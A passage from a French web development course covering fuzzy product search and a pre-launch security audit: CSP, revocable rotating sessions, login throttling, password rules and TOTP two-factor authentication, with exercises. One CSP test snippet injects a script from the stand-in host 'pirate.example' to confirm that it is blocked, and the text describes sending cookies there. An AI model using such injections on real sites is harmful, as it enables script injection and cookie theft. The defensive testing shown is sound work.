0,55 n'est pas sorti d'un chapeau. On a calculé, pour 25 recherches plausibles, la ressemblance avec chaque produit du catalogue, puis gardé le seuil qui laisse passer les vraies fautes (« imprimente » 0,57, « routeru » 0,63, « ondulleur » 0,73) et bloque les faux amis (« cable » ~ portable 0,50, « sol » ~ souris 0,50). On ajoute une longueur minimale de 4 lettres : sur 3 lettres, une faute de frappe ne se distingue plus d'un autre mot.

Ces cas sont devenus des **tests** (`test_recherche_tolere_les_fautes_de_frappe`, `test_fautes_de_frappe_seulement_sans_resultat_exact`). Si quelqu'un modifie le seuil demain, les tests diront ce qu'il casse.

## 6. Pertinence : classer, pas seulement filtrer

Avec plus de résultats, l'ordre compte. Le tri « pertinence » enchaîne des critères, du plus fort au plus faible :

```python
ordre = (
    TEXTE_COMPACT.contains(func.compacter(texte)).desc(),  # le NOM contient la recherche
    plein_texte.desc(),                                    # correspondance plein texte
    func.word_similarity(func.normaliser(texte), TEXTE_MOTS).desc(),
    *ORDRES["recents"],                                    # départage stable
)
```

Un booléen se trie : `true` passe devant `false` avec `.desc()`. Pour « wifi », le routeur et le point d'accès (Wi-Fi dans le nom) passent avant l'imprimante, qui ne le mentionne que dans sa description.

## 7. Vérifier avec `EXPLAIN`

Sur 11 produits, PostgreSQL lit la table entière, plus vite que l'index. Pour voir s'il **saurait** utiliser l'index, on lui interdit le parcours séquentiel :

```sql
SET enable_seqscan = off;
EXPLAIN SELECT id FROM produits
WHERE compacter(nom || ' ' || coalesce(marque, '') || ' ' || reference) LIKE '%tplink%';
--  Bitmap Index Scan on produits_compact_idx
```

Détail instructif : le plan affiche `regexp_replace(normaliser(...))` au lieu de `compacter(...)`. PostgreSQL a **déplié** la fonction SQL, dans la requête comme dans la définition de l'index, et les deux correspondent toujours.

## Exercices de l'intermède 6

1. Que renvoie `compacter('Point d''accès Wi-Fi')` ?
2. Pourquoi ne pas avoir mis la **description** dans le texte compacté, alors que « wifi » doit aussi être trouvé dans les descriptions ?
3. Un client cherche « souris logitek ». Quel niveau trouve la souris Logitech, et pourquoi ?
4. Écrivez un test qui vérifie qu'une recherche « 3d » seule ne renvoie rien sur un catalogue sans imprimante 3D, mais que « imprimante » trouve l'imprimante.
5. Proposez une amélioration d'interface pour le cas où le niveau 2 a servi, et ce qu'il faudrait changer dans l'API pour la permettre.

<details><summary>Correction de l'exercice 1</summary>

`pointdacceswifi`. `normaliser` donne d'abord `point d'acces wifi` (minuscules, accent retiré, tiret retiré), puis `compacter` supprime tout ce qui n'est pas `a-z0-9` (espaces et apostrophe).
</details>

<details><summary>Correction de l'exercice 2</summary>

Une recherche de sous-chaîne sur un long texte fait des faux positifs avec les mots courts : « sol » est dans `solution`, `console`, `consolider`. Dans un nom de produit, court et précis, le risque est faible. Pour la description, on cherche donc des **mots entiers** (`\mwifi\M`) dans le texte normalisé, où « Wi-Fi » est devenu `wifi` grâce au retrait des tirets.
</details>

<details><summary>Correction de l'exercice 3</summary>

Le niveau 2. Au niveau 1, « souris » est présent, mais « logitek » n'est ni dans le texte compacté ni un mot de la description : la condition « chaque mot » échoue, et le plein texte aussi. Le niveau 1 compte donc zéro. Au niveau 2, « souris » (6 lettres) ressemble à 1,0 et « logitek » ressemble à « logitech » au-dessus de 0,55 : la souris est trouvée.
</details>

<details><summary>Correction de l'exercice 4</summary>

```python
def test_mot_court_exige_tel_quel(client, creer_produit):
    creer_produit("Imprimante laser", categorie="imprimantes")
    assert _noms(client, "3d") == []
    assert _noms(client, "imprimante") == ["Imprimante laser"]
```

« 3d » fait 2 caractères : il passe le filtre de `_mots()` (2 au moins) mais n'a pas droit à la ressemblance (4 au moins). Il doit donc être présent tel quel, et il ne l'est nulle part.
</details>

<details><summary>Correction de l'exercice 5</summary>

Afficher « Aucun résultat exact pour « imprimente ». Voici les produits les plus proches. » au-dessus de la liste. Il faut que l'API dise quel niveau a servi : par exemple un champ `approchee: bool` dans la réponse paginée de `/api/produits` (le modèle `Page` deviendrait spécifique à la recherche), ou un en-tête HTTP `X-Recherche: approchee` lu par `rechercherProduits` dans `api.ts`. Le champ est plus simple à tester et à typer.

C'est ce qui a été fait ensuite :
- le service renvoie un `NamedTuple` `Resultats(produits, total, approchee)`. Les appels existants qui lisaient `[1]` (le total) continuent de marcher, puisqu'un NamedTuple reste un tuple ; ceux qui déballaient deux valeurs ont été adaptés (`produits, total, _ = …`) ;
- la route renvoie `PageProduits`, une sous-classe de `Page[ProduitResume]` avec `approchee: bool = False`. L'héritage d'un modèle Pydantic générique garde tous les champs, et les autres listes paginées ne changent pas ;
- côté boutique, le type `PageProduits = Page<ProduitResume> & { approchee: boolean }` (intersection TypeScript), un compteur « 1 produit proche » et un encadré explicatif (`test_recherche_approchee_est_signalee`).
</details>

---

# Intermède 7 — Sécuriser avant la mise en ligne (D-031 à D-034)

Avant d'ouvrir un site au public, on fait un **audit** : on vérifie méthodiquement ce qui protège déjà, et on cherche ce qui manque. On ne fait pas une liste générique (« ajouter un pare-feu, du chiffrement… »), on regarde **ce site-ci**. Cet intermède suit les quatre chantiers qui en sont sortis, un par décision.

## 1. L'audit : des faits, pas des impressions

| Question | Comment on l'a vérifié | Résultat |
|---|---|---|
| Une bibliothèque a-t-elle une faille connue ? | `npm audit --omit=dev`, `pip-audit -r requirements.txt` | 0 |
| Le trafic est-il chiffré, les cookies protégés ? | Lecture du `Caddyfile` et de `session.ts` | HTTPS, HSTS, `httpOnly`, `SameSite`, `Secure` |
| Que peut faire un script injecté ? | Recherche d'un en-tête `Content-Security-Policy` | **Aucune limite** (chantier 1) |
| Une déconnexion coupe-t-elle vraiment la session ? | Lecture de `auth/routes.py` | **Non**, le jeton reste valable 7 jours (chantier 2) |
| Peut-on deviner le mot de passe de l'administrateur ? | Lecture du limiteur | Limite par adresse IP **seulement** (chantier 3) |
| Un mot de passe volé suffit-il ? | — | **Oui** (chantier 4) |

`npm audit` et `pip-audit` comparent les versions installées à des bases publiques de failles (GitHub Advisory, PyPI Advisory). C'est gratuit et rapide : à relancer avant chaque mise à jour.

## 2. Chantier 1 : la politique de sécurité du contenu (D-031)

### Ce que fait une CSP

Une CSP est un en-tête HTTP qui dit au navigateur : « sur cette page, tu ne charges des scripts, des images, des polices… **que** depuis ces endroits ». Tout le reste est refusé, et signalé.

```
default-src 'self'          # par défaut : seulement notre domaine
connect-src 'self'          # fetch() seulement vers notre domaine
base-uri 'self'             # pas de <base href="https://pirate…">
form-action 'self'          # un formulaire ne peut pas poster ailleurs
frame-ancestors 'none'      # personne ne peut nous afficher dans un cadre
object-src 'none'           # pas de plugin (Flash, applets)
```

C'est une **défense en profondeur** : elle ne sert que si une autre protection a déjà échoué (une injection de script a réussi). Elle limite alors les dégâts. Avec notre politique, un script injecté ne peut pas charger un programme depuis `pirate.example`, ni envoyer `document.cookie` là-bas.

### Le dilemme du nonce et du prérendu

L'idéal serait d'interdire **tout** script en ligne, sauf ceux qui portent un **nonce** : un jeton aléatoire, différent à chaque requête, écrit à la fois dans l'en-tête CSP et dans les balises `<script nonce="…">` légitimes. Un attaquant ne peut pas deviner le nonce de la page qu'il attaque.

Mais un nonce n'existe qu'au moment de la requête. Or le **prérendu partiel** (`cacheComponents`, leçon 0.5) produit l'enveloppe de chaque page **au build**, une fois pour toutes, et Next.js y écrit ses données dans des `<script>` en ligne. Ces scripts n'auraient pas de nonce, et la page cesserait de fonctionner. La documentation de Next.js le dit noir sur blanc : nonce et prérendu partiel sont incompatibles.

C'est une vraie décision d'ingénieur, avec des coûts des deux côtés :

| | Nonce | Sans nonce (choisi) |
|---|---|---|
| Script en ligne injecté | bloqué | **exécuté**, mais ne peut rien charger ni envoyer ailleurs |
| Prérendu, cache, vitesse | perdus : chaque page rendue à chaque visite | conservés |
| Complexité | forcer le rendu dynamique partout | un en-tête dans `next.config.ts` |

On a choisi la seconde colonne, et **compensé** sa faiblesse en amont : la règle ESLint `react/no-danger` interdit `dangerouslySetInnerHTML`, la seule façon d'écrire du HTML non échappé avec React. Une injection devient alors très improbable, et la CSP n'est qu'un filet de sécurité.

### Tester qu'une protection protège

Une protection non testée n'existe pas. On a vérifié dans les deux sens :
- **Rien de légitime n'est bloqué** : un script Playwright parcourt la boutique, le panier, la commande et le back-office, en développement **et** avec la build de production (sans `'unsafe-eval'`), et compte les messages « Refused to… » de la console. Résultat : 0.
- **L'attaque est bloquée** : le même outil injecte un script externe, un `fetch` vers un autre domaine et une balise `<base>`.

```js
const s = document.createElement('script');
s.src = 'https://pirate.example/vol.js';
s.onerror = () => console.log('bloqué');   // c'est ce qui s'affiche
document.body.append(s);
```

### Savoir ce qui se passe en production

Avec `report-uri /csp-rapport`, le navigateur envoie un petit JSON à chaque blocage. Le Route Handler l'écrit dans le journal sur **une seule ligne** : `JSON.stringify` neutralise les retours à la ligne, sinon un rapport forgé pourrait fabriquer de fausses lignes de journal (injection de journaux). Le corps est limité à 8 ko et rien n'est stocké.

Piège rencontré en testant : avec `report-to`, Chrome **regroupe** les rapports et les envoie avec du retard. Le navigateur de test se fermait avant l'envoi : le point d'arrivée a été testé séparément, avec `curl`, dans les deux formats.

### Exercices du chantier 1

1. Le fondateur veut ajouter une carte Google Maps sur la page Contact (une `<iframe>`). Quelle directive bloquera la carte, et que faut-il changer ?
2. Pourquoi `upgrade-insecure-requests` n'est-il envoyé qu'en production ?
3. Un rapport arrive : `CSP bloquée : "script-src-elem" "chrome-extension://abc…" sur "https://em2d.sn/panier"`. Faut-il corriger la politique ?

<details><summary>Correction de l'exercice 1</summary>

`frame-src 'none'` interdit toute `<iframe>`. Il faut autoriser le domaine précis de la carte, par exemple `frame-src https://www.google.com`, et **rien de plus large**. C'est l'occasion de se demander si un lien « Ouvrir dans Google Maps » ne suffirait pas : un tiers de moins à qui le navigateur du client parle.
</details>

<details><summary>Correction de l'exercice 2</summary>

Cette directive demande au navigateur de transformer chaque adresse `http://` en `https://`. En développement, les photos viennent de `http://localhost:8000`, qui n'a pas de HTTPS : elles ne s'afficheraient plus. En production, tout passe par Caddy en HTTPS.
</details>

<details><summary>Correction de l'exercice 3</summary>

Non. C'est une **extension** installée dans le navigateur d'un client qui essaie d'injecter son propre script : la CSP fait son travail. Il faut s'inquiéter quand les blocages se répètent sur une même page avec une adresse de **notre** site ou d'un service que nous avons choisi : là, c'est la politique qui oublie une ressource légitime.
</details>

## 3. Chantier 2 : des sessions qu'on peut fermer (D-032)

### Le problème des jetons « sans état »

Un JWT est **autoporteur** : l'API le vérifie avec sa seule clé, sans rien chercher en base. C'est son avantage (rapide, pas de stockage) et son défaut : l'API n'a **aucun moyen** d'oublier un jeton qu'elle a signé. « Se déconnecter » effaçait les cookies de **ce** navigateur, mais un jeton recopié ailleurs restait valable jusqu'à son expiration, 7 jours pour le jeton de renouvellement.

La solution consiste à réintroduire un peu d'état, juste assez :

```
jeton = { sub: 42, sid: "c44d…", type: "acces", exp: … }
                    │
                    └──► sessions_connexion (id = "c44d…", revoquee_le = NULL ?)
```

Le jeton reste signé et vérifié comme avant ; on ajoute seulement une lecture **par clé primaire** à chaque appel (`db.get(SessionConnexion, sid)`), de l'ordre de la milliseconde. Se déconnecter devient : remplir `revoquee_le`.

### La rotation et le piège du voleur patient

Révoquer ne suffit pas si personne ne sait qu'un jeton a été volé. La **rotation** le révèle :

1. Le jeton de renouvellement porte un identifiant unique, `jti`.
2. La session ne retient que le `jti` **courant**.
3. Chaque renouvellement en crée un nouveau, et l'ancien ne sert plus.

Si un ancien jeton revient, **deux** personnes ont le même jeton. Le serveur ne sait pas laquelle est le voleur, donc il ferme tout. Le vrai propriétaire se reconnecte avec son mot de passe ; le voleur, lui, ne le connaît pas.

### Le cas difficile : deux requêtes à la même milliseconde

Un client ouvre deux onglets juste après l'expiration de son jeton d'accès. Les deux renouvellent **avec le même jeton**, en même temps. Sans précaution :

| Instant | Onglet A | Onglet B |
|---|---|---|
| t0 | lit la session : courant = R1 ✓ | lit la session : courant = R1 ✓ |
| t1 | écrit courant = R2 | écrit courant = R3 |
| t2 | garde R2… | garde R3 |
| plus tard | présente R2 : **réutilisation !** session fermée | |

C'est une **condition de course** (*race condition*), la même famille que « vendre deux fois le dernier article » (D-022). Même remède : verrouiller la ligne.

```python
session = db.scalars(
    select(SessionConnexion).where(SessionConnexion.id == sid).with_for_update()
).first()
```

B attend que A ait fini. Il lit alors « courant = R2, précédent = R1 » et présente R1 : c'est le jeton **précédent**, et il vient d'être remplacé il y a moins de 60 secondes. B reçoit donc **les mêmes jetons que A**. Comment les retrouver sans les stocker ? Le jeton de renouvellement est fabriqué **uniquement** à partir de la session (`jti`, `iat` = `renouvelee_le`, `exp` = `expire_le`), et HMAC-SHA256 est déterministe : même contenu + même clé = même signature, octet pour octet.

Vérifié avec 5 requêtes `curl` lancées en parallèle : 5 réponses identiques.

### Le piège côté Next.js : écrire un cookie au mauvais moment

Avant D-032, `jetonAcces()` renouvelait aussi pendant l'**affichage** d'une page. Next.js y interdit d'écrire un cookie : le nouveau jeton servait pour la requête, puis était perdu, et ce n'était pas grave, on recommençait la fois suivante. Avec la rotation, c'est devenu une bombe :

1. la page renouvelle R1 → R2, mais ne peut pas enregistrer R2 ;
2. le navigateur garde R1 ;
3. deux minutes plus tard, il présente R1, et l'API voit un voleur.

La règle est donc devenue : **un seul endroit renouvelle**, celui qui peut toujours écrire les cookies, `src/proxy.ts`. Il passe désormais avant toutes les pages, Server Actions et Route Handlers. C'est un bon réflexe général : quand une opération a un effet de bord (ici, consommer un jeton à usage unique), on la fait à **un seul** endroit, et là où son résultat est sûr d'être gardé.

### Les tests qui comptent

Un test de sécurité vérifie ce que l'**attaquant** essaie, pas seulement le chemin normal. Quelques-uns des 13 tests de `test_sessions.py` :

- le jeton d'accès copié **avant** la déconnexion répond 401 **après** ;
- un ancien jeton de renouvellement présenté après le délai de grâce : 401, session révoquée, **et** le jeton le plus récent du propriétaire ne marche plus ;
- un jeton bien signé mais sans `sid` (l'ancien format) est refusé ;
- un `sid` valide placé dans le jeton d'**un autre** compte est refusé.

Pour tester « 2 minutes plus tard » sans attendre 2 minutes, on recule la date dans la base : `session.renouvelee_le -= timedelta(minutes=2)`. En le faisant, un test a été arrêté par la base elle-même. Il créait une session expirée **avant** sa création, et la contrainte `CHECK (expire_le > cree_le)` l'a refusée. Une contrainte protège aussi des erreurs dans les tests.

### Exercices du chantier 2

1. Pourquoi la route `/api/auth/deconnexion` demande-t-elle le jeton de **renouvellement**, et pas le jeton d'accès ?
2. Un client se plaint : « je suis déconnecté tout seul, sans raison, depuis le Wi-Fi de l'hôtel ». Le journal d'audit montre `session.reutilisation` pour son compte. Quelles sont les deux explications possibles, et comment les départager avec `sessions_connexion` ?
3. Écrivez la requête SQL qui compte, par motif, les sessions révoquées au cours des 7 derniers jours.
4. Pourquoi l'index `sessions_connexion_actives_idx` est-il **partiel** (`WHERE revoquee_le IS NULL`) ?

<details><summary>Correction de l'exercice 1</summary>

Le jeton d'accès expire au bout de 15 minutes, et le navigateur efface alors son cookie. Une personne qui clique « Se déconnecter » après une pause n'en a peut-être plus. Le jeton de renouvellement, lui, est là tant que la session vit, et le posséder prouve qu'on détient la session. La route répond toujours 204, même avec un jeton invalide : il n'y a rien à apprendre à un curieux, et la personne veut partir de toute façon.
</details>

<details><summary>Correction de l'exercice 2</summary>

1. **Un vrai vol** : quelqu'un d'autre a utilisé une copie du jeton (poste partagé, cookie volé).
2. **Une réponse perdue** : le Wi-Fi a coupé pendant un renouvellement. L'API a fait la rotation, mais la réponse n'est jamais arrivée, et le navigateur a réessayé plus de 60 s après avec l'ancien jeton. C'est la limite connue de D-032.

Pour départager, on compare l'`adresse_ip` de la session (celle de la connexion) avec l'adresse notée dans l'entrée `session.reutilisation` du journal d'audit. Une même adresse, à l'hôtel, oriente vers la coupure ; une adresse d'un autre pays oriente vers un vol, et on conseille alors de changer le mot de passe.
</details>

<details><summary>Correction de l'exercice 3</summary>

```sql
SELECT motif, count(*) AS sessions
FROM sessions_connexion
WHERE revoquee_le >= now() - interval '7 days'
GROUP BY motif
ORDER BY sessions DESC;
```

Les sessions actives ont `motif` NULL et `revoquee_le` NULL : la condition du `WHERE` les écarte déjà.
</details>

<details><summary>Correction de l'exercice 4</summary>

Les deux recherches par utilisateur (« déconnecter partout », désactivation d'un compte) ne visent que les sessions **actives**. Avec le temps, les sessions fermées deviennent l'immense majorité de la table, jusqu'à leur purge à 30 jours. Un index partiel ne contient que les lignes utiles : il est plus petit, plus rapide à parcourir et à mettre à jour. PostgreSQL l'utilise dès que la requête reprend la même condition (`revoquee_le IS NULL`), ce que fait `revoquer_sessions()`.
</details>

## 4. Chantier 3 : une connexion plus difficile à forcer (D-033)

### Le botnet et le limiteur par IP

Le limiteur de l'étape 1 compte les essais **par adresse IP** : 10 par quart d'heure. Contre un attaquant seul sur sa machine, c'est efficace. Mais un **botnet** (des milliers d'ordinateurs ou de caméras piratés) dispose de milliers d'adresses :

| | 1 machine | 5 000 machines |
|---|---|---|
| Essais par quart d'heure, limite par IP | 10 | 50 000 |
| Essais par quart d'heure, limite par compte | 5 | **5** |

D'où un second compteur, par **compte visé**. Les deux se complètent : le premier freine celui qui essaie **beaucoup de comptes** depuis une adresse, le second celui qui vise **un compte** depuis beaucoup d'adresses.

### Trois détails qui font la différence

1. **Compter aussi les comptes qui n'existent pas.** Si seul un vrai compte pouvait être bloqué, la réponse 429 dirait à l'attaquant « ce compte existe ». C'est le même principe que le hachage factice de l'étape 1 : la réponse ne doit rien révéler.
2. **Refuser avant de vérifier.** Un compte bloqué reçoit 429 même avec le **bon** mot de passe. Sinon, l'attaquant continuerait d'essayer et reconnaîtrait le bon à sa réponse différente (200 au lieu de 429).
3. **Ne compter que les échecs, et remettre à zéro après une réussite.** La personne qui se trompe deux fois, puis réussit, repart de zéro.

Le revers est un **déni de service ciblé** : 5 faux mots de passe toutes les 15 minutes bloquent le vrai titulaire. Aucune limite n'y échappe ; on l'accepte parce que le blocage est court et visible dans la page Sécurité, et que la double authentification (chantier 4) permettra de relâcher la limite.

### Ce qui rend un mot de passe faible

Les outils de cassage ne tirent pas au hasard. Dans l'ordre, ils essaient :
1. les mots de passe déjà volés ailleurs : des milliards, publiés ;
2. des mots courants, avec des variantes (« soleil » → « Soleil2026!! ») ;
3. ce qui concerne la victime : son nom, son e-mail, le site.

`mots_de_passe.py` refuse exactement ces trois familles, plus les suites de clavier. Et il ne demande **pas** « une majuscule, un chiffre, un symbole » : cette règle produit « Motdepasse1! », dans toutes les listes, et pénible à retenir. Quatre mots au hasard (« baobab mamie fleurit mai ») font plus de 25 caractères et résistent bien mieux. C'est aussi la position de l'ANSSI et du NIST.

Une technique Python utile ici :

```python
@cache                       # functools : le résultat est gardé après le 1er appel
def mots_courants() -> frozenset[str]:
    with LISTE.open(encoding="utf-8") as fichier:
        return frozenset(l.strip() for l in fichier if l.strip() and not l.startswith("#"))
```

La liste (9 566 mots) n'est lue qu'une fois. Un `frozenset` répond à `mot in courants` en temps constant, même avec un million d'entrées, alors qu'une liste Python serait parcourue du début à la fin.

### Un validateur qui voit plusieurs champs

Pour refuser « fatou.diop.2026 » quand on s'appelle Fatou Diop, il faut comparer **deux** champs. Un `@field_validator` ne voit que le sien ; un `@model_validator(mode="after")` s'exécute une fois tous les champs validés :

```python
@model_validator(mode="after")
def mot_de_passe_robuste(self) -> "Inscription":
    mots_de_passe.valider(self.mot_de_passe, self.email, self.nom_complet)
    return self
```

Conséquence côté Next.js : l'erreur n'est rattachée à aucun champ (`"loc": ["body"]`). Le formulaire s'en sert pour la placer sous le mot de passe.

### Voir les attaques

Un contrôle silencieux protège, mais n'apprend rien à personne. Chaque refus va au journal d'audit, en ajout seul, et la page **Sécurité** les montre avec ce qu'il faut faire. Deux choix de **minimisation des données** :
- pour un compte inconnu, l'e-mail tapé n'est **pas** gardé : c'est souvent la faute de frappe d'un vrai client ;
- les connexions réussies ne sont notées que pour l'équipe.

### Exercices du chantier 3

1. Avec les deux limiteurs (10 essais par IP, 5 échecs par compte, par quart d'heure), combien de mots de passe un attaquant disposant de **3 adresses IP** peut-il essayer en une heure sur le compte `admin@em2d.sn` ? Et sur 100 comptes différents ?
2. Pourquoi « Passw0rd2026! » est-il refusé alors que « Passw0rd » ne figure pas tel quel dans la liste ? Suivez le code de `probleme()`.
3. Un collègue propose : « Bloquons le compte jusqu'à ce que l'administrateur le débloque, c'est plus sûr. » Que répondez-vous ?
4. Écrivez la requête SQL qui liste les 5 adresses IP ayant le plus d'échecs de connexion sur les 7 derniers jours.

<details><summary>Correction de l'exercice 1</summary>

Sur **un** compte : 5 échecs par quart d'heure quel que soit le nombre d'adresses, soit **20 par heure**. Les 3 adresses n'y changent rien : c'est tout l'intérêt du compteur par compte.

Sur **100** comptes : c'est la limite par IP qui joue, 10 essais par adresse et par quart d'heure, soit 3 × 10 × 4 = **120 essais par heure** au total, répartis sur les comptes. Chaque compte reste sous ses 5 échecs.
</details>

<details><summary>Correction de l'exercice 2</summary>

`_simplifier` met en minuscules : `passw0rd2026!`. Puis `base = re.sub(r"[^a-z]+$", "", compact)` retire ce qui n'est pas une lettre **à la fin** : `2026!` disparaît, il reste `passw0rd` (le `0` est au milieu, il reste). `passw0rd` figure dans la liste des mots courants : refusé. C'est le « mot courant + chiffres et symboles » que les outils essaient en premier.
</details>

<details><summary>Correction de l'exercice 3</summary>

C'est offrir à n'importe qui un bouton « bloquer le compte de l'administrateur pour de bon » : 5 essais suffiraient, et l'administrateur bloqué ne pourrait plus débloquer personne, lui compris. Un blocage court et automatique ralentit l'attaquant autant (20 essais par heure, c'est des siècles pour une phrase de passe), sans donner ce pouvoir.
</details>

<details><summary>Correction de l'exercice 4</summary>

```sql
SELECT adresse_ip, count(*) AS echecs
FROM journal_audit
WHERE action = 'connexion.echec'
  AND cree_le >= now() - interval '7 days'
GROUP BY adresse_ip
ORDER BY echecs DESC
LIMIT 5;
```
</details>

## 5. Chantier 4 : un mot de passe volé ne suffit plus (D-034)

### Trois familles de preuves

Pour prouver qui l'on est, on peut montrer :
1. ce que l'on **sait** : un mot de passe ;
2. ce que l'on **possède** : un téléphone, une clé ;
3. ce que l'on **est** : une empreinte digitale.

Le chantier 3 a rendu le mot de passe difficile à **deviner**. Il reste facile à **voler** : faux e-mail, réutilisation sur un site piraté, regard par-dessus l'épaule. La double authentification ajoute une preuve d'une **autre famille** : le voleur du mot de passe n'a pas le téléphone.

### Pourquoi TOTP

| | SMS | E-mail | TOTP | Passkey |
|---|---|---|---|---|
| Coût | payant par message | gratuit | gratuit | gratuit (appareil récent) |
| Sans réseau | non | non | **oui** | oui |
| Fraude connue | échange de carte SIM | même mot de passe que le site | hameçonnage en temps réel | aucune courante |
| Complexité | fournisseur à intégrer | envoi d'e-mails à créer | **50 lignes** | élevée |

TOTP est le meilleur rapport protection/simplicité pour une petite équipe. Les passkeys protègent mieux (elles sont liées au vrai nom de domaine, un faux site ne peut pas les relayer) : ce sera l'étape d'après.

### Le calcul, pas à pas

Le téléphone et le serveur partagent un **secret** (20 octets aléatoires), transmis une fois par le QR code. Ensuite, chacun calcule de son côté, sans jamais communiquer :

1. **Le pas** : le nombre de tranches de 30 s depuis le 1ᵉʳ janvier 1970. À 10 h 00 min 15 s puis à 10 h 00 min 29 s, c'est le même pas ; à 10 h 00 min 31 s, le suivant.
2. **L'empreinte** : `HMAC-SHA1(secret, pas)`. Le HMAC mélange le secret et le message : sans le secret, impossible de le calculer, même en connaissant le pas et mille codes précédents.
3. **La troncature** : on lit 4 octets de l'empreinte à une position donnée par son dernier octet, puis on garde 6 chiffres.

```python
def code_au_pas(secret: str, pas: int) -> str:
    cle = base64.b32decode(secret)
    empreinte = hmac.new(cle, struct.pack(">Q", pas), hashlib.sha1).digest()
    decalage = empreinte[-1] & 0x0F                     # 0 à 15
    nombre = struct.unpack(">I", empreinte[decalage : decalage + 4])[0] & 0x7FFFFFFF
    return str(nombre % 10**6).zfill(6)                  # « 081804 » garde son 0
```

Quatre modules de la bibliothèque standard font tout :
- `struct.pack(">Q", pas)` écrit le pas en 8 octets, poids fort en premier (`>`), comme l'exige la RFC. `struct` traduit entre nombres Python et octets bruts : indispensable dès qu'on implémente un protocole.
- `hmac` et `hashlib` calculent l'empreinte.
- `base64.b32decode` : le secret est en **base 32** (A-Z, 2-7), recopiable à la main sans confondre 0 et O.
- `secrets.token_bytes(20)` le génère. Surtout pas `random` : il est prévisible, conçu pour les simulations, pas pour la sécurité.

On ne fait pas confiance à son propre code de cryptographie sans **vecteurs de test** : la RFC 6238 donne, pour un secret fixé, le code attendu à des instants précis. `tests/test_totp.py` les vérifie tous.

### Accepter l'horloge, refuser le rejeu

L'horloge d'un téléphone peut avoir quelques secondes d'écart, et la personne met du temps à taper. On accepte donc le pas courant, le précédent et le suivant (±30 s). Mais un code reste alors utilisable 90 secondes : quelqu'un qui le voit par-dessus l'épaule pourrait s'en servir juste après. D'où `totp_dernier_pas` : on enregistre le pas du dernier code accepté, et on refuse tout pas qui n'est **pas plus récent**.

Deux requêtes simultanées avec le même code pourraient lire `totp_dernier_pas` avant que l'autre ne l'écrive. Comme pour la rotation des jetons (chantier 2), on verrouille la ligne :

```python
db.scalar(select(Utilisateur).where(Utilisateur.id == u.id).with_for_update(of=Utilisateur))
```

`of=Utilisateur` : le rôle est chargé par une **jointure externe**, et PostgreSQL refuse `FOR UPDATE` sur le côté facultatif d'une jointure externe. On précise donc quelle table verrouiller.

### Le secret au repos

Le serveur doit pouvoir **relire** le secret pour calculer les codes : on ne peut pas le hacher comme un mot de passe. On le **chiffre** (Fernet : AES + HMAC, de la bibliothèque `cryptography`). Une copie volée de la base ne donne alors que des secrets illisibles.

Et la clé ? Plutôt qu'une nouvelle variable d'environnement à ne pas oublier, on la **dérive** de `JWT_CLE` avec HKDF et une étiquette (`info=b"em2d:totp:v1"`) : une seule clé à gérer, deux usages qui ne se mélangent pas. Le prix : changer `JWT_CLE` rend les secrets illisibles. C'est écrit dans le guide de sécurité, avec la commande qui répare.

### Les codes de secours

Un téléphone se perd. Dix codes à usage unique, montrés **une seule fois**, permettent d'entrer sans lui. On les stocke en empreinte SHA-256 et non en Argon2 : 29¹⁰ possibilités tirées au hasard, c'est hors de portée même avec un hachage rapide. La lenteur d'Argon2 ne sert qu'aux secrets que des humains choisissent, donc devinables.

### Une nouvelle dépendance, un nouvel audit

`segno` et `cryptography` entrent dans `requirements.txt`. Avant de valider, on relance `pip-audit` (§ 1) : la version choisie au départ, `cryptography` 46.0.7, avait **7 failles connues**. Aucune ne touchait Fernet ni HKDF, mais on ne livre pas un chantier de sécurité avec une bibliothèque vulnérable : passage à 51.0.1, et l'audit repasse à 0. Le réflexe à retenir : **une dépendance ajoutée, un audit relancé**.

### La connexion en deux étapes

Le mot de passe juste ne donne plus une session mais un **jeton d'étape** : un JWT de 5 minutes, de type `etape_double_auth`, refusé par toutes les autres routes. Next.js le range dans un cookie `httpOnly` et affiche la page du code. Le compteur d'échecs du chantier 3 s'applique aussi aux codes.

### Exercices du chantier 4

1. Avec Python et le secret de la RFC (`GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ`, soit « 12345678901234567890 » en base 32), calculez le code à l'instant 59 (59 secondes après le 1ᵉʳ janvier 1970). Vous devez trouver `287082`.
2. Un attaquant connaît le mot de passe. Il essaie des codes au hasard, 5 par quart d'heure. Combien de temps lui faut-il en moyenne ? (Attention : combien de codes sont acceptés à un instant donné ?)
3. Pourquoi l'activation **ferme-t-elle les autres sessions** du compte ?
4. Écrivez la requête SQL qui liste les comptes de l'équipe (actifs, pas les clients) **sans** double authentification.
5. Pourquoi la désactivation demande-t-elle le mot de passe **et** un code, alors que la personne est déjà connectée ?

<details><summary>Correction de l'exercice 1</summary>

```python
import base64, hashlib, hmac, struct
cle = base64.b32decode("GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ")   # b"12345678901234567890"
pas = 59 // 30                                               # 1
h = hmac.new(cle, struct.pack(">Q", pas), hashlib.sha1).digest()
o = h[-1] & 0x0F
print(str((struct.unpack(">I", h[o:o + 4])[0] & 0x7FFFFFFF) % 10**8).zfill(8))
```

La RFC donne ses vecteurs en **8 chiffres** : `94287082`. Nos 6 chiffres sont les 6 derniers : `287082`, car `n % 10**6` est le reste des 8 chiffres modulo un million.
</details>

<details><summary>Correction de l'exercice 2</summary>

Avec la tolérance de ±1 pas, **3 codes** sont acceptés à chaque instant : la probabilité de réussir un essai est 3 / 1 000 000. Il faut en moyenne 1 000 000 / 3 ≈ 333 333 essais. À 5 par quart d'heure, soit 480 par jour : 333 333 / 480 ≈ **694 jours, près de 2 ans**. Il aurait pu aussi avoir de la chance plus tôt. Mais c'est **après** avoir volé le mot de passe, et chaque échec apparaît dans la page Sécurité : l'administrateur aura changé le mot de passe bien avant.

C'est en écrivant ce chantier qu'on a corrigé un commentaire du code, qui annonçait « des dizaines d'années ». Refaire le calcul vaut mieux qu'une intuition.
</details>

<details><summary>Correction de l'exercice 3</summary>

On active souvent la double authentification **parce qu'**on soupçonne un vol du mot de passe. Si l'intrus a déjà une session ouverte, la double authentification ne lui demanderait rien : elle ne joue qu'à la connexion. Fermer les autres sessions le met dehors ; pour revenir, il lui faudrait le code. La session en cours, elle, est gardée : la personne n'est pas déconnectée au milieu de l'activation.
</details>

<details><summary>Correction de l'exercice 4</summary>

```sql
SELECT u.email, r.code AS role
FROM utilisateurs u
JOIN roles r ON r.id = u.role_id
WHERE r.code <> 'client'
  AND u.actif
  AND u.totp_active_le IS NULL
ORDER BY r.code, u.email;
```

`totp_active_le`, pas `totp_secret` : un secret peut exister sans avoir été confirmé (QR code affiché, puis abandon).
</details>

<details><summary>Correction de l'exercice 5</summary>

